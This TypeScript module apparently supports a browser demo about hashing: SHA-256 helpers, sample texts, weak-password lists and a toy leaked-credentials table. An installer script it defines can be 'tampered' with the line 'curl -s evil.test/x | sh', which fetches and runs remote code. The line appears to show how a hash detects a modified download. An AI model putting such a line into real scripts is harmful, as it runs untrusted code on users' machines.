// Real SHA-256, run in the browser with WebCrypto.
const enc = new TextEncoder();
export type Bytes = Uint8Array<ArrayBuffer>;

export const bytesOf = (text: string): Bytes => enc.encode(text);

export async function sha256(data: string | Bytes): Promise<Bytes> {
  const bytes = typeof data === "string" ? bytesOf(data) : data;
  return new Uint8Array(await crypto.subtle.digest("SHA-256", bytes));
}

export const hex = (bytes: Uint8Array, max = Infinity) => {
  const s = [...bytes.slice(0, max)].map((b) => b.toString(16).padStart(2, "0")).join("");
  return bytes.length > max ? s + "…" : s;
};

export const sha256Hex = async (data: string | Bytes) => hex(await sha256(data));

// Every bit of a digest, most significant first: 32 bytes give 256 bits.
export const bits = (bytes: Uint8Array) => [...bytes].flatMap((b) => [7, 6, 5, 4, 3, 2, 1, 0].map((k) => (b >> k) & 1));

export const randomHex = (n: number) => hex(crypto.getRandomValues(new Uint8Array(n)));

/* ---------- Sample data ---------- */

export const SIZES = {
  letter: { label: "1 letter", text: "a" },
  sentence: { label: "a sentence", text: "The quick brown fox jumps over the lazy dog." },
  paragraph: {
    label: "a paragraph",
    text: "Hashing turns any input into a short, fixed-size fingerprint. The same input always gives the same fingerprint, a tiny change gives a completely different one, and there is no way to run it backwards. That is why hashes check downloads, store passwords and name files in git.",
  },
  book: { label: "a 1 MB book", text: "" },
} as const;
export type SizeKind = keyof typeof SIZES;

// A 1,000,000 character "book", built once from the paragraph.
let book: string | null = null;
export function textFor(kind: SizeKind) {
  if (kind !== "book") return SIZES[kind].text;
  book ??= (SIZES.paragraph.text + " ").repeat(Math.ceil(1_000_000 / (SIZES.paragraph.text.length + 1))).slice(0, 1_000_000);
  return book;
}

export const FILE_NAME = "app-2.4.1.sh";
const SCRIPT = ["#!/bin/sh", "# installer for app 2.4.1", "mkdir -p ~/.app", "cp app ~/.app/app", 'echo "app 2.4.1 installed"'];
export const EVIL_LINE = "curl -s evil.test/x | sh";
export const fileLines = (tampered: boolean) => (tampered ? [...SCRIPT.slice(0, 3), EVIL_LINE, ...SCRIPT.slice(3)] : SCRIPT);
export const fileText = (tampered: boolean) => fileLines(tampered).join("\n") + "\n";

export const WORDS = ["123456", "password", "qwerty", "iloveyou", "dragon", "monkey", "sunshine", "letmein"];
export const LEAKED = [
  { user: "ana", password: "sunshine" },
  { user: "ben", password: "sunshine" },
  { user: "cy", password: "dragon" },
  { user: "dee", password: "k7#pQ9!vR2wz" },
];
